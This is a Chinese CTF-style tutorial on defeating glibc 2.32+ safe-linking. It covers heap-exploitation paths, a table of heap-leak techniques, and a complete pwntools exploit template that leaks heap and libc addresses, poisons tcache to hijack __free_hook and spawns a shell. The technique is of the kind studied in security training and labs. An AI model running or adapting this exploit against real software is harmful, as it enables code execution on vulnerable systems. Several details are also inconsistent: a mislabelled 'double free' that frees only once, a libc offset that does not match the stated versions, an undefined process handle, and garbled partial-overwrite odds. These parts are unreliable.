# safe-linking 深入利用（glibc 2.32+）

glibc 2.32 引入 safe-linking，对 tcache/fastbin 的 fd 指针做异或保护：`PROTECT_PTR(fd) = fd >> 12 ^ fd`。这要求攻击者在构造任意分配前，必须先 leak heap base。

## safe-linking 原理

```c
// glibc 源码：malloc.c
#define PROTECT_PTR(pos, ptr) \
  ((__typeof (ptr)) ((((size_t) pos) >> 12) ^ ((size_t) ptr)))
#define REVEAL_PTR(ptr) PROTECT_PTR (&ptr, ptr)
```

- 存储时：`fd_stored = (chunk_addr >> 12) ^ fd_real`
- 取用时：`fd_real = (chunk_addr >> 12) ^ fd_stored`

**核心：fd 的真实值 = (chunk 地址 >> 12) ^ 存储值**。chunk 地址的高 12 位就是 heap base 的高 12 位，因此需要 leak heap base。

## 绕过路径

### 路径 1：先 leak heap base，再正常 tcache poisoning

**前置：需要一个 leak 原语（UAF 读、格式化字符串、OOB 读等）**

```python
# Step 1: leak heap base
# 申请一个 chunk，free 进 tcache，然后读取 fd
add(0, 0x20, b'A')
free(0)
# 此时 chunk 的 fd 字段 = PROTECT_PTR(chunk_addr, NULL) = chunk_addr >> 12
leaked = show(0)
heap_base = (leaked << 12) - chunk_offset  # 计算 heap base

# Step 2: 构造 safe-linking 保护后的 fd
def protect_ptr(heap_base, target):
    return (heap_base >> 12) ^ target

# Step 3: double free 或 UAF 覆盖 fd
fake_fd = protect_ptr(heap_base, target_addr)
edit(0, p64(fake_fd))

# Step 4: 分配两次，拿到 target_addr 的 chunk
add(1, 0x20)  # 拿回原 chunk
add(2, 0x20)  # 拿到 target_addr
edit(2, payload)  # 在 target_addr 写入
```

### 路径 2：large bin attack 不需要 heap base leak

**large bin 的 fd/bk 不经过 safe-linking**（large bin 用的是 bk_nextsize/fd_nextsize，不是 fd 指针本身），可以利用 large bin 覆盖 global_max_fast 或 _IO_list_all。

```python
# 利用条件：能控制 large bin 的 bk_nextsize
# 效果：覆盖 global_max_fast 为一个超大值，使所有分配走 fastbin 路径
# 然后 fastbin attack（fastbin 也受 safe-linking，但 global_max_fast 改大后可绕过某些检查）
```

### 路径 3：House of Einherjar / 负尺寸

通过伪造负的 chunk size，使 chunk 在 unsorted bin 合并时发生越界。safe-linking 不检查 chunk size 的合理性，只保护 fd 指针。

### 路径 4：tcache stashing unlink attack

利用 tcache 和 unsorted bin 之间的交互，绕过 safe-linking 的 fd 保护。

```python
# 原理：
# 1. 在 tcache 中放几个 chunk
# 2. 在 unsorted bin 中放一个 chunk
# 3. 分配一个大 chunk 触发 unsorted bin 遍历
# 4. unsorted bin 遍历会把小 chunk 放入 tcache，过程中利用 bk 指针（不受 safe-linking 保护）
```

### 路径 5：fastbin double free 配合 safe-linking

fastbin 的 fd 也受 safe-linking 保护，但 fastbin 的 double free 检查较弱（只检查链表头）。

```python
# 需要先 leak heap base
# double free 后覆盖 fd 为 protected(target)
```

## heap base leak 技巧汇总

| 方法 | 条件 | 原理 |
|------|------|------|
| UAF 读 tcache fd | 有 UAF 读原语 | free 后 fd = addr >> 12 |
| 格式化字符串 | 栈上有堆指针 | 直接读堆地址 |
| OOB 读相邻 chunk | 堆溢出读 | 读下一个 chunk 的 fd/bk |
| large bin fd/bk | 有 large bin chunk | large bin fd 指向 main_arena，bk 指向堆 |
| 未初始化堆内存 | calloc 未用、realloc | 残留的堆指针 |
| partial overwrite | 只覆写 fd 低字节 | 1/16 概率爆破高字节 |

## partial overwrite 爆破（无 leak 时）

如果无法 leak heap base，可以只覆写 fd 的低 1-2 字节，爆破高位。

```python
# fd 的高位是 heap_base >> 12，与目标地址高位相同
# 覆写低 2 字节 = 1/16 概率（堆地址末 4 位固定为 0x000，所以实际爆破 12 位中的低 8 位）
target = heap_chunk_near_target  # 堆上一个已知位置附近
partial = target & 0xffff  # 只覆写低 16 位
payload = p64(partial)  # 高位保持原值
# 成功率 1/16 ~ 1/256，看覆写字节数
```

## safe-linking + tcache 完整利用模板

```python
from pwn import *

context.binary = elf = ELF('./vuln')
libc = ELF('./libc.so.6')

def add(idx, size, data=b'A'):
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'idx: ', str(idx).encode())
    p.sendlineafter(b'size: ', str(size).encode())
    p.sendafter(b'data: ', data)

def free(idx):
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'idx: ', str(idx).encode())

def show(idx):
    p.sendlineafter(b'> ', b'3')
    p.sendlineafter(b'idx: ', str(idx).encode())
    return p.recvline().strip()

def edit(idx, data):
    p.sendlineafter(b'> ', b'4')
    p.sendlineafter(b'idx: ', str(idx).encode())
    p.sendafter(b'data: ', data)

# === Step 1: leak heap base ===
add(0, 0x20)
free(0)
leaked = u64(show(0).ljust(8, b'\x00'))
heap_base = leaked << 12
log.success(f'heap base = {hex(heap_base)}')

# === Step 2: leak libc base ===
# 申请 unsorted bin 范围的 chunk
for i in range(7):
    add(i, 0x80)
add(7, 0x80)  # 防止与 top chunk 合并
for i in range(7):
    free(i)  # 填满 tcache
free(7)      # 进 unsorted bin
libc_leak = u64(show(7).ljust(8, b'\x00'))
libc.address = libc_leak - 0x1ecbe0  # main_arena 偏移
log.success(f'libc base = {hex(libc.address)}')

# === Step 3: tcache poisoning 到 __free_hook (2.34-) 或 _IO_FILE (2.34+) ===
target = libc.sym['__free_hook']  # 2.34 以下
# 2.34+ 用 _IO_2_1_stdout_ 附近

def protect(heap_base, target):
    return (heap_base >> 12) ^ target

# 构造 double free
add(0, 0x20)
free(0)
edit(0, p64(protect(heap_base, target)))
add(1, 0x20)  # 拿回原 chunk
add(2, 0x20)  # 拿到 target

# === Step 4: 写 target ===
edit(2, p64(libc.sym['system']))  # 或 one_gadget

# === Step 5: 触发 ===
add(3, 0x20, b'/bin/sh\x00')
free(3)
p.interactive()
```

## 常见坑

1. **heap base 计算** — `leaked << 12` 得到的是近似值，需要减去 chunk 偏移。chunk 偏移 = chunk 在堆中的位置 - heap_base。通常是 `leaked << 12 - 0x10` 或类似，需调试确认。
2. **PROTECT_PTR 的 pos** — 是 fd 字段的地址，不是 chunk 地址。fd 偏移 = chunk_addr + 0x10。`pos >> 12` 通常等于 `chunk_addr >> 12`（因为 0x10 < 0x1000），但不绝对。
3. **double free 检查** — 2.31+ tcache 有 key 字段检查，double free 前需覆盖 key 字段（chunk + 0x18）为非自身值。
4. **large bin 不受保护** — 优先考虑 large bin attack 路径，可省去 safe-linking 麻烦。

## 参考

- House of Einherjar / tcache stashing：见 heap-techniques.md
- FSOP 与 IO 利用：见 heap-fsop.md
- 2.34+ 无 hook 路径：见 glibc-2.34-post-hook.md
